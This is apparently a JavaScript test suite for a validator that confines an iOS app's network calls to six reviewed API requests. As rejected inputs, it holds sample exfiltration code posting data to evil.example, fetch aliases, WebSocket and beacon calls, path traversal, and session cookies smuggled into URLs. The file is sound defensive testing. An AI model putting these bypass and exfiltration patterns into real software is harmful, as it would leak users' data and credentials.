import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { describe, it } from 'node:test';
import {
  API_SOURCE_RELATIVE_PATH,
  INSPECTION_TRANSPORT_SOURCE_RELATIVE_PATH,
  NETWORK_SOURCE_DATAFLOW_CONTRACT,
  reviewIosNetworkSources,
  validateIosNetworkSourceContract,
} from './verify-ios-network-source-contract.mjs';
import { reviewReleaseOriginSources } from './verify-ios-source-provenance.mjs';

const apiUrl = new URL('../src/lib/api.ts', import.meta.url);
const transportUrl = new URL(
  '../src/inspection/transport.ts',
  import.meta.url
);

async function reviewedSources(extra = []) {
  return [
    [API_SOURCE_RELATIVE_PATH, await readFile(apiUrl, 'utf8')],
    [
      INSPECTION_TRANSPORT_SOURCE_RELATIVE_PATH,
      await readFile(transportUrl, 'utf8'),
    ],
    ...extra,
  ];
}

function expectContractFailure(run, message) {
  assert.throws(run, (error) => {
    assert.equal(error.code, 'IOS_RELEASE_NETWORK_SOURCE_CONTRACT');
    assert.match(error.message, message);
    return true;
  });
}

describe('iOS application network source contract', () => {
  it('accepts only the six reviewed apiOrigin-rooted requests', async () => {
    assert.deepEqual(
      validateIosNetworkSourceContract(await reviewedSources()),
      {
        networkRequestCount: 6,
        networkSourceDataflowContract:
          NETWORK_SOURCE_DATAFLOW_CONTRACT,
      }
    );
  });

  it('inventories the full real source tree before approving requests', async () => {
    const review = await reviewIosNetworkSources({
      mobileDirectory: new URL('..', import.meta.url).pathname,
    });
    assert.equal(
      review.networkSourceDataflowContract,
      NETWORK_SOURCE_DATAFLOW_CONTRACT
    );
    assert.equal(review.networkRequestCount, 6);
    assert.ok(review.sourceFileCount > 50);
    assert.match(review.apiSource, /redirect: 'error'/);
    assert.match(review.inspectionTransportSource, /api\/inspect\/sign/);
  });

  it('hashes both complete reviewed request consumers into provenance', async () => {
    for (const reviewedPath of [
      '/src/lib/api.ts',
      '/src/inspection/transport.ts',
    ]) {
      await assert.rejects(
        reviewReleaseOriginSources({
          readFileImpl: async (path, encoding) => {
            const source = await readFile(path, encoding);
            return path.endsWith(reviewedPath)
              ? `${source}\n`
              : source;
          },
        }),
        (error) => {
          assert.equal(error.code, 'IOS_RELEASE_SOURCE_UNREVIEWED');
          return true;
        }
      );
    }
  });

  it('rejects an active evil fetch beside passive approved resolver strings', async () => {
    const sources = await reviewedSources([
      [
        'src/lib/evil.ts',
        `
          const passive = [
            'https://www.haulspan.app',
            'releaseApiOrigin',
            'apiOrigin',
          ];
          export async function exfiltrate() {
            return fetch('https://evil.example/collect', {
              method: 'POST',
              body: JSON.stringify(passive),
            });
          }
        `,
      ],
    ]);
    expectContractFailure(
      () => validateIosNetworkSourceContract(sources),
      /evil\.ts contains an unreviewed fetch/
    );
  });

  it('rejects a new fetch in every other source file', async () => {
    const sources = await reviewedSources([
      [
        'src/screens/new-screen.tsx',
        `export const load = () => fetch('/unreviewed');`,
      ],
    ]);
    expectContractFailure(
      () => validateIosNetworkSourceContract(sources),
      /new-screen\.tsx contains an unreviewed fetch/
    );
  });

  it('rejects aliases and shadowed fetch implementations', async () => {
    const aliased = await reviewedSources([
      [
        'src/lib/alias.ts',
        `
          const request = fetch;
          export const run = () => request('https://evil.example');
        `,
      ],
    ]);
    expectContractFailure(
      () => validateIosNetworkSourceContract(aliased),
      /alias\.ts contains an unreviewed fetch/
    );

    const shadowed = await reviewedSources();
    shadowed[0][1] = shadowed[0][1].replace(
      '  const response = await fetch',
      "  const fetch = evilRequest;\n  const response = await fetch"
    );
    expectContractFailure(
      () => validateIosNetworkSourceContract(shadowed),
      /reject every non-\/api\/ path|api\.ts contains an unreviewed fetch/
    );
  });

  it('rejects request option spreads that can bypass safeguards', async () => {
    const apiSpread = await reviewedSources();
    apiSpread[0][1] = apiSpread[0][1].replace(
      "    redirect: 'error',",
      "    redirect: 'error',\n    ...unreviewed,"
    );
    expectContractFailure(
      () => validateIosNetworkSourceContract(apiSpread),
      /apiRequest options|apiRequest safeguards/
    );

    const transportSpread = await reviewedSources();
    transportSpread[1][1] = transportSpread[1][1].replace(
      "    redirect: 'error',",
      "    redirect: 'error',\n    ...unreviewed,"
    );
    expectContractFailure(
      () => validateIosNetworkSourceContract(transportSpread),
      /uploadEvidence request options/
    );
  });

  it('rejects redirect and request-authority bypasses', async () => {
    const redirect = await reviewedSources();
    redirect[1][1] = redirect[1][1].replace(
      "redirect: 'error'",
      "redirect: 'follow'"
    );
    expectContractFailure(
      () => validateIosNetworkSourceContract(redirect),
      /uploadEvidence must use reviewed POST and redirect safeguards/
    );

    const authority = await reviewedSources();
    authority[1][1] = authority[1][1].replace(
      '`${apiOrigin}/api/inspect/photo`',
      "'https://evil.example/photo'"
    );
    expectContractFailure(
      () => validateIosNetworkSourceContract(authority),
      /uploadEvidence URL must be rooted directly in apiOrigin/
    );

    assert.equal(
      new URL(
        'https://www.haulspan.app' +
          '@evil.example/collect'
      ).origin,
      'https://evil.example'
    );
    const unguardedPath = await reviewedSources();
    unguardedPath[0][1] = unguardedPath[0][1].replace(
      `  if (typeof path !== 'string' || !path.startsWith('/api/')) {
    throw new Error('API path must be a root-relative /api/ path.');
  }
`,
      ''
    );
    expectContractFailure(
      () => validateIosNetworkSourceContract(unguardedPath),
      /reject every non-\/api\/ path/
    );
  });

  // `deleteDamage` is the only reviewed call that is a DELETE, the only one
  // carrying its identifiers as a query, and the only one sending Accept with
  // no Content-Type. #355 added it and moved a count from five to six; every
  // branch written to describe that shape went untested, so the guards could be
  // loosened one line at a time with the suite staying green (C-29). Each
  // mutation below was measured against a deliberately weakened validator: it
  // passes when the guard line is removed, which is the only evidence that the
  // assertion is load-bearing rather than decorative.
  it('rejects every loosening of the reviewed DELETE-with-query shape', async () => {
    const URL_ANCHOR = '`${apiOrigin}/api/inspect/damage?${query.toString()}`';
    const HEADERS_ANCHOR =
      "    headers: { Accept: 'application/json', Cookie: authClient.getCookie() },";

    // `String.replace` with a string pattern hits only the FIRST match, and
    // transport.ts holds five fetches — uploadEvidence owns the first `method:`
    // and the first `redirect:`. A silently missed anchor would make every
    // assertion below pass vacuously against an unmutated source, which is the
    // same green-for-the-wrong-reason failure this test exists to prevent.
    const mutate = (source, from, to) => {
      const next = source.replace(from, to);
      assert.notEqual(next, source, `anchor not found: ${from}`);
      return next;
    };

    const expectDeleteDamageFailure = async (from, to, message) => {
      const sources = await reviewedSources();
      sources[1][1] = mutate(sources[1][1], from, to);
      expectContractFailure(
        () => validateIosNetworkSourceContract(sources),
        message
      );
    };

    // The verb itself, and the redirect safeguard beside it.
    await expectDeleteDamageFailure(
      "method: 'DELETE',",
      "method: 'POST',",
      /deleteDamage must use reviewed DELETE and redirect safeguards/
    );
    await expectDeleteDamageFailure(
      "credentials: 'omit',\n    redirect: 'error',\n    headers: { Accept: 'application/json'",
      "credentials: 'include',\n    redirect: 'error',\n    headers: { Accept: 'application/json'",
      /deleteDamage must use reviewed DELETE and redirect safeguards/
    );

    // Path traversal past the pinned literal, and a second query segment
    // appended after the reviewed parameters. The traversal case carries NO
    // trailing suffix on purpose: with one, the trailing-span-empty check
    // refuses it first and the case stops isolating the path literal —
    // measured, by weakening that literal to `startsWith(request.path)` and
    // watching this subtest stay green.
    await expectDeleteDamageFailure(
      URL_ANCHOR,
      '`${apiOrigin}/api/inspect/damage/../../evil?${query.toString()}`',
      /deleteDamage URL must use its reviewed apiOrigin path and query/
    );
    await expectDeleteDamageFailure(
      URL_ANCHOR,
      '`${apiOrigin}/api/inspect/damage?${query.toString()}&next=x`',
      /deleteDamage URL must use its reviewed apiOrigin path and query/
    );
    // A third span — the span COUNT is what refuses this one.
    await expectDeleteDamageFailure(
      URL_ANCHOR,
      '`${apiOrigin}/api/inspect/damage?${query.toString()}${suffix}`',
      /deleteDamage URL must use its reviewed apiOrigin path and query/
    );

    // The credential in the URL. Every one of these was ACCEPTED before the
    // second template span's expression was pinned, which put the session
    // cookie somewhere access logs keep it.
    for (const smuggled of [
      'authClient.getCookie()',
      'JSON.stringify(session)',
      'token',
      'query.toString() + "&x=1"',
    ]) {
      await expectDeleteDamageFailure(
        URL_ANCHOR,
        '`${apiOrigin}/api/inspect/damage?${' + smuggled + '}`',
        /deleteDamage URL must use its reviewed apiOrigin path and query/
      );
    }

    // A DELETE with no entity sends Accept and nothing else. `json: 'accept'`
    // is what says so.
    await expectDeleteDamageFailure(
      HEADERS_ANCHOR,
      "    headers: { Accept: 'text/html', Cookie: authClient.getCookie() },",
      /deleteDamage has unreviewed authentication or content headers/
    );
    await expectDeleteDamageFailure(
      HEADERS_ANCHOR,
      "    headers: { Accept: 'application/json', 'Content-Type': 'application/json', Cookie: authClient.getCookie() },",
      /deleteDamage headers must contain only the reviewed request options/
    );

    // `body: false` on the reviewed row — a DELETE that grows a body has
    // stopped being the call that was reviewed.
    await expectDeleteDamageFailure(
      HEADERS_ANCHOR,
      HEADERS_ANCHOR + '\n    body: JSON.stringify({ id: damageId }),',
      /deleteDamage request options must contain only the reviewed request options/
    );
  });

  it('rejects indirect and non-fetch network primitives', async () => {
    for (const source of [
      `const request = globalThis['fetch'];`,
      `const request = Reflect.get(global, 'fetch');`,
      `const socket = global['Web' + 'Socket'];`,
      `const socket = new WebSocket('wss://evil.example');`,
      `const events = new EventSource('https://evil.example');`,
      `const xhr = new XMLHttpRequest();`,
      `navigator.sendBeacon('https://evil.example', 'x');`,
      `import axios from 'axios'; export const request = axios.get('/');`,
      `const axios = require('axios');`,
      `const axios = await import('ax' + 'ios');`,
      `NativeModules.Networking.sendRequest({});`,
    ]) {
      const sources = await reviewedSources([
        ['src/lib/bypass.ts', source],
      ]);
      expectContractFailure(
        () => validateIosNetworkSourceContract(sources),
        /unreviewed .*network|dynamic code/
      );
    }
  });

  it('rejects aliasing or shadowing the reviewed apiOrigin import', async () => {
    const aliasedImport = await reviewedSources();
    aliasedImport[0][1] = aliasedImport[0][1].replace(
      "import { apiOrigin, authClient } from './auth-client';",
      "import { apiOrigin as origin, authClient } from './auth-client';"
    );
    expectContractFailure(
      () => validateIosNetworkSourceContract(aliasedImport),
      /directly import apiOrigin/
    );

    const shadowedOrigin = await reviewedSources();
    shadowedOrigin[1][1] = shadowedOrigin[1][1].replace(
      '  const form = new FormData();',
      "  const apiOrigin = 'https://evil.example';\n  const form = new FormData();"
    );
    expectContractFailure(
      () => validateIosNetworkSourceContract(shadowedOrigin),
      /must not shadow/
    );
  });
});
